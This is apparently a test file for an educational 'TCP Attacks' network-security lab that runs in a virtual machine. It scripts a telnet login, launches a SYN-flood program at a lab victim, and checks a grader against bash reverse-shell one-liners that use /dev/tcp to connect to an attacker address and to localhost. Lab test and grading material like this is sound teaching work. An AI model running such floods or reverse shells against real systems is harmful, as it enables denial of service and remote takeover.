import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { LABS_DIR, loadLab } from "../../src/lab/load.ts";
import { run, sh } from "../../src/vm/boot.ts";
import { runCheck, startLab, type LabVm } from "../../src/vm/lab.ts";

describe("TCP Attacks lab", { timeout: 1_200_000 }, () => {
  let m: LabVm;
  before(async () => {
    m = await startLab(await loadLab(join(LABS_DIR, "tcp-attacks")));
    assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
  });
  after(async () => {
    await m?.close();
  });

  test("telnet from a user to the victim logs in as seed", async () => {
    // Driven by the prompts, not by fixed sleeps, so a slow machine (CI) cannot send the password early.
    const script = String.raw`
import os, select, subprocess, sys, time
p = subprocess.Popen(["telnet", "10.9.0.5"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
seen = b""
def expect(pattern, timeout=60):
    global seen
    end = time.time() + timeout
    while time.time() < end:
        ready, _, _ = select.select([p.stdout], [], [], 0.5)
        if ready:
            chunk = os.read(p.stdout.fileno(), 4096)
            if not chunk:
                break
            seen += chunk
            if pattern in seen:
                return
    sys.stdout.write(seen.decode(errors="replace"))
    sys.exit("timed out waiting for %r" % pattern)
def send(text):
    p.stdin.write(text.encode() + b"\r\n")
    p.stdin.flush()
expect(b"login: ")
send("seed")
expect(b"Password:")
send("dees")
expect(b"$ ")
send("echo LOGIN-OK-$((6*7))")
expect(b"LOGIN-OK-42")
send("exit")
p.wait(timeout=30)
sys.stdout.write(seen.decode(errors="replace"))
`;
    const r = await run(m.vm, `ip netns exec user1 python3 - <<'PY'\n${script}\nPY`, { timeoutMs: 180_000 });
    assert.equal(r.exitCode, 0, r.stdout + r.stderr);
    assert.match(r.stdout, /LOGIN-OK-42/, r.stdout);
    // SEED-style, with the host: a sniffer waits for "$ ".
    assert.match(r.stdout, /seed@victim:~\$ /, r.stdout);
  });

  test("SEED's C SYN flood fills the victim's queue (check 01)", async () => {
    await sh(m.vm, "cd /tmp && gcc -o synflood /opt/seed/lab/files/volumes/synflood.c", { timeoutMs: 120_000 });
    await sh(m.vm, "ip netns exec victim ip tcp_metrics flush; (timeout 40 /tmp/synflood 10.9.0.5 23 > /dev/null 2>&1 &)");
    let result = await runCheck(m, "01");
    for (let i = 0; i < 15 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 2000));
      result = await runCheck(m, "01");
    }
    assert.ok(result.passed, result.hint);
  });

  // Runs before the positive test, whose shell stays connected to the attacker for a while.
  test("a shell connected to a listener inside the victim fails check 04", async () => {
    // Negative fixture, not an attack: the shell's peer is 127.0.0.1, not the attacker.
    try {
      await sh(m.vm, "(ip netns exec victim setsid nc -l 127.0.0.1 9090 > /dev/null 2>&1 < /dev/zero &)");
      await sh(m.vm, "sleep 1; (ip netns exec victim setsid bash -c \"exec bash -i <>/dev/tcp/127.0.0.1/9090 >&0 2>&0\" > /dev/null 2>&1 &)");
      await sh(m.vm, "sleep 2; ip netns exec victim ss -Htnp state established '( dport = :9090 )' | grep -q '\"bash\"'");
      const result = await runCheck(m, "04");
      assert.equal(result.passed, false);
    } finally {
      await sh(m.vm, "pkill -f '[/]dev/tcp/127.0.0.1/9090' || true; pkill -f 'nc -l 127.0.0.1 [9]090' || true");
    }
  });

  test("a reverse shell from the victim passes check 04", async () => {
    await sh(m.vm, "(sleep 30 | nc -lnv 10.9.0.1 9090 > /dev/null 2>&1 &)");
    await sh(m.vm, "sleep 1; (ip netns exec victim setsid bash -c '/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1' > /dev/null 2>&1 &)");
    let result = await runCheck(m, "04");
    for (let i = 0; i < 10 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 1000));
      result = await runCheck(m, "04");
    }
    assert.ok(result.passed, result.hint);
  });
});
